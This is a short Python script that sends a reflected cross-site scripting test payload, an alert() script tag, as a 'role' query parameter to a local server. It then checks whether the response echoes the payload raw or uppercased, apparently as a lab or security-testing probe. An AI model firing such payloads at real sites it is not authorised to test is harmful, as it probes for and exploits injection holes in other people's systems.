import urllib.parse
import urllib.request

payload = '<script>alert("XSS_M3")</script>'
expected_upper = payload.upper()
query = urllib.parse.urlencode({"role": payload})
url = f"http://127.0.0.1:8000/?{query}"

with urllib.request.urlopen(url, timeout=5) as resp:
    body = resp.read().decode("utf-8", errors="replace")
    print("Status:", resp.status)
    print("Reflected raw:", payload in body)
    print("Reflected uppercased:", expected_upper in body)
